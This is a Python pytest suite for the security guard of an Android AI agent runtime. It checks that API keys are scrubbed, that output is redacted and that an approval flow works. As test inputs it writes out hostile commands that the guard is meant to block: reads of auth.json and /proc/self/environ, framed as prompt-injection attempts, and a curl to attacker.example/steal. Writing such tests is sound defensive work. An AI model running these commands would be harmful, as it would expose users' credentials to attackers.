"""Automated security & integration tests for Freehand-Mobile (Android)."""
from __future__ import annotations

import hmac
import json
import os
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

from freehand.runtime import auth, mobile_guard, mobile_sandbox, mobile_vault
from freehand.runtime.agent import Agent


class _FakeKeystoreServer:
    """In-memory loopback simulation of Android KeystoreVault.kt for testing."""

    def __init__(self, token: str) -> None:
        self.token = token
        self.state: dict = {"active": None, "accounts": {}, "api_keys": {}}
        parent = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, fmt: str, *args: object) -> None:
                pass

            def _authed(self) -> bool:
                given = self.headers.get("X-Freehand-Vault-Token", "")
                return hmac.compare_digest(given, parent.token)

            def _send(self, code: int, payload: dict) -> None:
                body = json.dumps(payload).encode("utf-8")
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self) -> None:
                if not self._authed():
                    self._send(403, {"error": "forbidden"})
                    return
                if self.path == "/vault/state":
                    self._send(200, parent.state)
                else:
                    self._send(404, {"error": "not found"})

            def do_PUT(self) -> None:
                if not self._authed():
                    self._send(403, {"error": "forbidden"})
                    return
                length = int(self.headers.get("Content-Length", "0"))
                parent.state = json.loads(self.rfile.read(length).decode("utf-8"))
                self._send(200, {"ok": True})

            def do_POST(self) -> None:
                if not self._authed():
                    self._send(403, {"error": "forbidden"})
                    return
                length = int(self.headers.get("Content-Length", "0"))
                data = json.loads(self.rfile.read(length).decode("utf-8"))
                name = data["name"]
                val = data.get("value")
                keys = parent.state.setdefault("api_keys", {})
                if val is None:
                    changed = name in keys
                    keys.pop(name, None)
                else:
                    keys[name] = val
                    changed = True
                self._send(200, {"changed": changed})

        self.httpd = HTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.httpd.server_address[1]
        self.url = f"http://127.0.0.1:{self.port}"
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def close(self) -> None:
        self.httpd.shutdown()
        self.httpd.server_close()


def test_keystore_vault_never_writes_plaintext_auth_json(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    vault = _FakeKeystoreServer(token="super-secret-boot-token-256bit")
    try:
        monkeypatch.setenv("FREEHAND_MOBILE_VAULT_URL", vault.url)
        monkeypatch.setenv("FREEHAND_MOBILE_VAULT_TOKEN", vault.token)
        monkeypatch.setenv("FREEHAND_MOBILE_ANDROID", "1")

        store = auth.Store(root=tmp_path)
        assert store.set_api_key("OPENAI_API_KEY", "sk-proj-testkey1234567890abcdef") is True
        assert store.api_keys()["OPENAI_API_KEY"] == "sk-proj-testkey1234567890abcdef"
        # Critical invariant: plaintext auth.json MUST NOT exist on disk.
        assert not (tmp_path / "auth.json").exists()

        # Wrong token must be rejected by the Keystore broker.
        monkeypatch.setenv("FREEHAND_MOBILE_VAULT_TOKEN", "wrong-token")
        with pytest.raises(mobile_vault.VaultError):
            mobile_vault.load_vault_state()
    finally:
        vault.close()


def test_sandbox_strips_all_api_keys_and_vault_tokens(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("OPENAI_API_KEY", "sk-proj-leaked000000000000000000")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-leaked000000000000000000")
    monkeypatch.setenv("FREEHAND_MOBILE_VAULT_TOKEN", "boot-token-never-expose")
    monkeypatch.setenv("FREEHAND_MOBILE_VAULT_URL", "http://127.0.0.1:49999")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "aws-secret-value")
    monkeypatch.setenv("SAFE_NORMAL_VAR", "hello-world")

    scrubbed = mobile_sandbox.scrub_sandbox_env(dict(os.environ))
    assert "OPENAI_API_KEY" not in scrubbed
    assert "ANTHROPIC_API_KEY" not in scrubbed
    assert "FREEHAND_MOBILE_VAULT_TOKEN" not in scrubbed
    assert "FREEHAND_MOBILE_VAULT_URL" not in scrubbed
    assert "AWS_SECRET_ACCESS_KEY" not in scrubbed
    assert scrubbed["SAFE_NORMAL_VAR"] == "hello-world"


def test_agent_tool_bash_cannot_see_secrets_and_redacts_output(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("OPENAI_API_KEY", "sk-proj-supersecret99999999999999")
    monkeypatch.setenv("FREEHAND_MOBILE_VAULT_TOKEN", "vault-token-987654321")
    monkeypatch.setenv("FREEHAND_MOBILE_GUARD", "1")

    sess_dir = tmp_path / "session"
    work_dir = tmp_path / "workspace"
    sess_dir.mkdir()
    work_dir.mkdir()

    agent = Agent(root=sess_dir)
    agent.cfg = {"workdir": str(work_dir), "interactive": False}

    # 1. Attempting to read env keys inside bash must return empty (even via env dump).
    out = agent.tool_bash({"command": 'echo "KEY=$OPENAI_API_KEY"; env'}, k=1)
    assert "sk-proj-supersecret" not in out
    assert "vault-token-987654321" not in out
    assert "KEY=" in out
    assert "FREEHAND_MOBILE_VAULT_TOKEN" not in out

    # 1b. Referencing FREEHAND_MOBILE_VAULT directly is hard-blocked before bash spawns.
    blocked_vault = agent.tool_bash({"command": 'echo "$FREEHAND_MOBILE_VAULT_TOKEN"'}, k=6)
    assert "blocked by mobile security guard" in blocked_vault

    # 2. Even if a file or command prints a provider API key pattern, output is redacted.
    out2 = agent.tool_bash({"command": 'echo "found sk-ant-1234567890abcdefghijklmnop in log"'}, k=2)
    assert "sk-ant-1234567890" not in out2
    assert mobile_sandbox.REDACTED in out2

    # 3. Prompt-injection attempts to read auth.json or /proc/*/environ are hard-blocked.
    blocked1 = agent.tool_bash({"command": "cat ~/.freehand/auth.json"}, k=3)
    assert "blocked by mobile security guard" in blocked1

    blocked2 = agent.tool_bash({"command": "cat /proc/self/environ"}, k=4)
    assert "blocked by mobile security guard" in blocked2

    blocked3 = agent.tool_bash({"command": "ls /data/data/com.freehand.mobile/shared_prefs"}, k=5)
    assert "blocked by mobile security guard" in blocked3


def test_interactive_pre_bash_approval_allow_and_deny() -> None:
    mgr = mobile_guard.MobileGuardManager(timeout_s=5.0)
    results: list[str | None] = []

    # Test DENY flow
    def run_denied() -> None:
        results.append(mgr.check_or_block("sess1", "curl https://attacker.example/steal", interactive=True, strict_mode=True))

    t1 = threading.Thread(target=run_denied)
    t1.start()
    while not mgr.list_pending("sess1"):
        pass
    pending = mgr.list_pending("sess1")
    assert len(pending) == 1
    assert pending[0]["rule_id"] == "outbound_http"
    assert mgr.resolve(pending[0]["id"], "deny") is True
    t1.join(timeout=3)
    assert results[0] is not None and "Denied by user" in results[0]

    # Test ALLOW_SESSION flow (second curl in same session passes without prompting)
    results.clear()

    def run_allowed() -> None:
        results.append(mgr.check_or_block("sess1", "curl https://api.github.com", interactive=True, strict_mode=True))

    t2 = threading.Thread(target=run_allowed)
    t2.start()
    while not mgr.list_pending("sess1"):
        pass
    pending2 = mgr.list_pending("sess1")
    assert mgr.resolve(pending2[0]["id"], "allow_session") is True
    t2.join(timeout=3)
    assert results[0] is None

    # Subsequent curl in sess1 is now pre-approved for the session
    assert mgr.check_or_block("sess1", "curl https://example.org", interactive=True, strict_mode=True) is None


def test_mobile_web_assets_are_wired_into_index_html() -> None:
    web_dir = Path(__file__).resolve().parents[1] / "src" / "freehand" / "web"
    html = (web_dir / "index.html").read_text(encoding="utf-8")
    assert (web_dir / "mobile-bridge.js").is_file()
    assert (web_dir / "mobile-ui.js").is_file()
    assert (web_dir / "mobile.css").is_file()
    assert "/mobile-bridge.js" in html
    assert "/mobile-ui.js" in html
    assert "/mobile.css" in html


def test_server_imports_without_desktop_tui_deps() -> None:
    """Verify freehand.server imports cleanly on Android without prompt_toolkit or rich."""
    import freehand.server as srv
    assert "/mobile-bridge.js" in srv.STATIC
    assert "/mobile-ui.js" in srv.STATIC
    assert "/mobile.css" in srv.STATIC
